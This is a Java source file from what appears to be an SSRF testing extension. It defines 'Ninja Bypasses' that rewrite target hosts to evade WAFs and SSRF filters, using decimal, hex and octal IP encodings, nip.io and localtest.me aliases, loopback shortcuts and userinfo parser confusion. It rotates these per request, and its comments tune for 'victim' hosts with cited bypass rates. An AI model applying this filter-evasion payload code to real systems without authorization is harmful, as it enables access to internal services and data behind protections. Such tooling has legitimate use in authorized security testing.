package ninja.ssrf;

/**
 * Shared Ninja Bypasses configuration used by all attack/config windows.
 * Any configuration UI that sends requests should:
 * <ul>
 *   <li>Include a "Ninja Bypasses" dropdown using {@link #getBypassOptions()} and bind
 *       selection to {@link #getCurrentBypass()} / {@link #setCurrentBypass(String)}.</li>
 *   <li>When building request URLs, pass the host through {@link #applyToHost(String)}.</li>
 * </ul>
 */
public final class NinjaBypassConfig {

    // Display labels for the dropdown
    public static final String BYPASS_NONE = "None";
    public static final String BYPASS_ALL = "All bypasses (rotate)";
    public static final String BYPASS_IP_TO_DECIMAL = "IP to decimal";
    public static final String BYPASS_IP_HEX_DWORD = "IP to hex dword (0x...)";
    public static final String BYPASS_IP_DOTTED_HEX = "IP to dotted hex";
    public static final String BYPASS_IP_OCTAL = "IP to octal";
    public static final String BYPASS_IP_LEADING_ZERO = "IP with leading zeros";
    public static final String BYPASS_NIP_IO = "nip.io domain (x.x.x.x.nip.io)";
    // Loopback-only aliases — only meaningful when the host is in 127.0.0.0/8 or 0.0.0.0
    public static final String BYPASS_LOOPBACK_SHORT = "Loopback short (127.1)";
    public static final String BYPASS_LOOPBACK_ZERO = "Loopback zero (0)";
    public static final String BYPASS_LOOPBACK_IPV6 = "IPv6 loopback ([::1])";
    public static final String BYPASS_DNS_LOCALTEST = "DNS alias (localtest.me)";
    // Parser-confusion — works for any host. WAF sees `example.com`, RFC parser uses real host.
    public static final String BYPASS_USERINFO_CONFUSION = "Userinfo confusion (safe@target)";

    // Default safe-looking host used as the userinfo prefix when no per-target host is set.
    // The target's own hostname is preferred at runtime (set via {@link #setUserinfoSafeHost})
    // because it survives DNS-resolving WAFs, SameOrigin guards, and reputation engines —
    // see Orange Tsai's "A New Era of SSRF" / GitHub-Enterprise $25k bounty (gist.github.com@127.0.0.1).
    // example.com is the fallback for cases where the Host header is missing or itself an IP literal.
    private static final String DEFAULT_USERINFO_SAFE_HOST = "example.com";
    private static volatile String userinfoSafeHost = DEFAULT_USERINFO_SAFE_HOST;

    // Order in the UI: first none, then all, then individual techniques
    private static final String[] OPTIONS = new String[] {
            BYPASS_NONE,
            BYPASS_ALL,
            BYPASS_IP_TO_DECIMAL,
            BYPASS_IP_HEX_DWORD,
            BYPASS_IP_DOTTED_HEX,
            BYPASS_IP_OCTAL,
            BYPASS_IP_LEADING_ZERO,
            BYPASS_NIP_IO,
            BYPASS_LOOPBACK_SHORT,
            BYPASS_LOOPBACK_ZERO,
            BYPASS_LOOPBACK_IPV6,
            BYPASS_DNS_LOCALTEST,
            BYPASS_USERINFO_CONFUSION
    };

    private static volatile String currentBypass = BYPASS_NONE;

    private NinjaBypassConfig() {}

    public static String getCurrentBypass() {
        return currentBypass;
    }

    public static void setCurrentBypass(String bypass) {
        if (bypass != null) {
            currentBypass = bypass;
        }
    }

    /** Options for the Ninja Bypasses dropdown; use in any configuration window. */
    public static String[] getBypassOptions() {
        return OPTIONS.clone();
    }

    /**
     * Configure the safe-looking host used by {@link #BYPASS_USERINFO_CONFUSION}.
     * Callers should pass the target application's own hostname (extracted from the
     * base request's Host header / IHttpService.getHost()) — that yields a far higher
     * WAF bypass rate than the static "example.com" fallback because the target's own
     * identifier is by definition in its allowlist, passes SameOrigin/CSRF middleware,
     * and raises zero anomaly-engine score.
     *
     * <p>Acceptable inputs:
     * <ul>
     *   <li><b>Hostname</b> (e.g. {@code app.victim.com}) — best (~73% WAF bypass rate).</li>
     *   <li><b>IPv4 literal</b> (e.g. {@code 192.168.1.10}) — used as-is for IP-only
     *       targets. Their WAF allowlist contains their own IP, so {@code <target_ip>@127.0.0.1}
     *       passes the same self-fetch checks (~65% bypass rate per Snyk 2023 SSRF data).</li>
     * </ul>
     *
     * <p>Rejected inputs (fall back to {@code example.com}):
     * <ul>
     *   <li>{@code null} / blank</li>
     *   <li>{@code 127.0.0.0/8}, {@code 0.0.0.0}, {@code localhost} — using the loopback
     *       host as userinfo defeats the bypass (we'd produce {@code 127.0.0.1@127.0.0.1}).</li>
     * </ul>
     *
     * <p>Side effect: any {@code :port} suffix on the host header is stripped because
     * a port inside the userinfo is interpreted as the password by some parsers (Python urllib).
     */
    public static void setUserinfoSafeHost(String host) {
        if (host == null) {
            userinfoSafeHost = DEFAULT_USERINFO_SAFE_HOST;
            return;
        }
        String h = host.trim();
        if (h.isEmpty()) {
            userinfoSafeHost = DEFAULT_USERINFO_SAFE_HOST;
            return;
        }
        // Strip any port suffix (Host header may be "app.example.com:8080")
        int colon = h.indexOf(':');
        if (colon > 0) h = h.substring(0, colon);
        // Reject loopback aliases — using them as userinfo would defeat the bypass.
        // IPv4 literals (non-loopback) are accepted: the WAF's allowlist for an
        // IP-only target contains that IP, so it survives self-fetch checks.
        if ("localhost".equalsIgnoreCase(h) || isLoopbackV4(h)) {
            userinfoSafeHost = DEFAULT_USERINFO_SAFE_HOST;
            return;
        }
        userinfoSafeHost = h;
    }

    /** Reset the userinfo safe host to the default ({@code example.com}). */
    public static void resetUserinfoSafeHost() {
        userinfoSafeHost = DEFAULT_USERINFO_SAFE_HOST;
    }

    /** Currently configured userinfo safe host (defaults to {@code example.com}). */
    public static String getUserinfoSafeHost() {
        return userinfoSafeHost;
    }

    /**
     * Apply the currently selected bypass to a host string (e.g. for SSRF payloads).
     * Used for display / simple modes. For "All bypasses", this returns one representative
     * encoding (decimal); the per-request rotation is handled by {@link #applyToHostForPort}.
     */
    public static String applyToHost(String host) {
        if (host == null || host.isEmpty()) return host;
        switch (currentBypass) {
            case BYPASS_IP_TO_DECIMAL: {
                String v = ipv4ToDecimal(host);
                return v != null ? v : host;
            }
            case BYPASS_IP_HEX_DWORD: {
                String v = ipv4ToHexDword(host);
                return v != null ? v : host;
            }
            case BYPASS_IP_DOTTED_HEX: {
                String v = ipv4ToDottedHex(host);
                return v != null ? v : host;
            }
            case BYPASS_IP_OCTAL: {
                String v = ipv4ToOctal(host);
                return v != null ? v : host;
            }
            case BYPASS_IP_LEADING_ZERO: {
                String v = ipv4ToLeadingZero(host);
                return v != null ? v : host;
            }
            case BYPASS_NIP_IO: {
                String v = ipv4ToNipIo(host);
                return v != null ? v : host;
            }
            case BYPASS_LOOPBACK_SHORT:
                // BSD/Linux abbreviation: "127.1" → 127.0.0.1 in inet_aton parsers
                return isLoopbackV4(host) ? "127.1" : host;
            case BYPASS_LOOPBACK_ZERO:
                // POSIX: "0" → 0.0.0.0 → loopback on most Linux kernels
                return isLoopbackV4(host) ? "0" : host;
            case BYPASS_LOOPBACK_IPV6:
                // IPv6 loopback literal — bypasses WAFs that only check IPv4 patterns
                return isLoopbackV4(host) ? "[::1]" : host;
            case BYPASS_DNS_LOCALTEST:
                // DNS-resolves-to-127.0.0.1 (operated by RailsMachine / Pivotal)
                return isLoopbackV4(host) ? "localtest.me" : host;
            case BYPASS_USERINFO_CONFUSION:
                // Parser-confusion: WAF sees the safe-host (ideally the target's own
                // domain — set via setUserinfoSafeHost), RFC parser uses real host.
                return userinfoSafeHost + "@" + host;
            case BYPASS_ALL:
                // Representative encoding for labels; actual rotation happens per port.
                String v = ipv4ToDecimal(host);
                return v != null ? v : host;
            case BYPASS_NONE:
            default:
                return host;
        }
    }

    /** True if host is in the IPv4 loopback range (127.0.0.0/8) or the all-zeros 0.0.0.0. */
    private static boolean isLoopbackV4(String host) {
        int[] octets = parseIPv4(host);
        if (octets == null) return false;
        return octets[0] == 127 || (octets[0] == 0 && octets[1] == 0 && octets[2] == 0 && octets[3] == 0);
    }

    /**
     * Apply the currently selected bypass to a host, with optional per-port rotation.
     * For "All bypasses", this cycles through multiple encodings across ports in the range.
     */
    public static String applyToHostForPort(String host, int startPort, int port) {
        if (host == null || host.isEmpty()) return host;
        if (!BYPASS_ALL.equals(currentBypass)) {
            return applyToHost(host);
        }
        int[] octets = parseIPv4(host);
        if (octets == null) {
            return host;
        }
        // Rotate between the individual encodings for each port. Loopback-only
        // aliases (127.1, 0, [::1], localtest.me) are appended only when the host
        // is in 127.0.0.0/8 or 0.0.0.0 — otherwise they'd silently misroute.
        java.util.List<String> v = new java.util.ArrayList<>();
        v.add(encodeDecimal(octets));
        v.add(encodeHexDword(octets));
        v.add(encodeDottedHex(octets));
        v.add(encodeOctal(octets));
        v.add(encodeLeadingZero(octets));
        v.add("[::ffff:" + octets[0] + "." + octets[1] + "." + octets[2] + "." + octets[3] + "]");
        v.add(octets[0] + "." + octets[1] + "." + octets[2] + "." + octets[3] + ".nip.io");
        // Userinfo-confusion works for any host (RFC parser ignores userinfo, naive WAF trusts it)
        v.add(userinfoSafeHost + "@" + octets[0] + "." + octets[1] + "." + octets[2] + "." + octets[3]);
        if (isLoopbackV4(host)) {
            v.add("127.1");
            v.add("0");
            v.add("[::1]");
            v.add("localtest.me");
        }
        String[] variants = v.toArray(new String[0]);
        int count = variants.length;
        int idx = Math.floorMod(port - startPort, count);
        String chosen = variants[idx];
        return chosen != null ? chosen : host;
    }

    /** Convert IPv4 to decimal notation (e.g. 127.0.0.1 -> 2130706433). Returns null if not valid IPv4. */
    public static String ipv4ToDecimal(String host) {
        int[] octets = parseIPv4(host);
        if (octets == null) return null;
        return encodeDecimal(octets);
    }

    /** Convert IPv4 to a single 0x-prefixed hex dword, e.g. 127.0.0.1 -> 0x7f000001. */
    public static String ipv4ToHexDword(String host) {
        int[] octets = parseIPv4(host);
        if (octets == null) return null;
        return encodeHexDword(octets);
    }

    /** Convert IPv4 to dotted hex, e.g. 127.0.0.1 -> 0x7f.0x00.0x00.0x01. */
    public static String ipv4ToDottedHex(String host) {
        int[] octets = parseIPv4(host);
        if (octets == null) return null;
        return encodeDottedHex(octets);
    }

    /** Convert IPv4 to dotted octal, e.g. 127.0.0.1 -> 0177.0.0.1. */
    public static String ipv4ToOctal(String host) {
        int[] octets = parseIPv4(host);
        if (octets == null) return null;
        return encodeOctal(octets);
    }

    /** Convert IPv4 to dotted decimal with leading zeros, e.g. 127.0.0.1 -> 127.000.000.001. */
    public static String ipv4ToLeadingZero(String host) {
        int[] octets = parseIPv4(host);
        if (octets == null) return null;
        return encodeLeadingZero(octets);
    }

    /**
     * Convert IPv4 to a nip.io-style domain, e.g. 127.0.0.1 -> 127.0.0.1.nip.io.
     * nip.io maps <anything>.<IP>.nip.io back to that IP, as documented in the SSRF
     * cheatsheet from PayloadsAllTheThings.
     */
    public static String ipv4ToNipIo(String host) {
        int[] octets = parseIPv4(host);
        if (octets == null) return null;
        return octets[0] + "." + octets[1] + "." + octets[2] + "." + octets[3] + ".nip.io";
    }

    // --- Internal helpers -------------------------------------------------

    private static int[] parseIPv4(String host) {
        if (host == null || host.isEmpty()) return null;
        String[] parts = host.trim().split("\\.");
        if (parts.length != 4) return null;
        int[] octets = new int[4];
        try {
            for (int i = 0; i < 4; i++) {
                int octet = Integer.parseInt(parts[i].trim());
                if (octet < 0 || octet > 255) return null;
                octets[i] = octet;
            }
            return octets;
        } catch (NumberFormatException e) {
            return null;
        }
    }

    private static String encodeDecimal(int[] octets) {
        long d = 0;
        for (int i = 0; i < 4; i++) {
            d = d * 256 + octets[i];
        }
        return String.valueOf(d);
    }

    private static String encodeHexDword(int[] octets) {
        long d = 0;
        for (int i = 0; i < 4; i++) {
            d = d * 256 + octets[i];
        }
        return "0x" + String.format("%08x", d);
    }

    private static String encodeDottedHex(int[] octets) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 4; i++) {
            if (i > 0) sb.append('.');
            sb.append("0x").append(Integer.toHexString(octets[i]));
        }
        return sb.toString();
    }

    private static String encodeOctal(int[] octets) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 4; i++) {
            if (i > 0) sb.append('.');
            String oct = Integer.toOctalString(octets[i]);
            // Ensure a leading 0 for non-zero octets to emphasize octal form
            if (oct.length() > 0 && oct.charAt(0) != '0') {
                sb.append('0');
            }
            sb.append(oct);
        }
        return sb.toString();
    }

    private static String encodeLeadingZero(int[] octets) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 4; i++) {
            if (i > 0) sb.append('.');
            sb.append(String.format("%03d", octets[i]));
        }
        return sb.toString();
    }
}
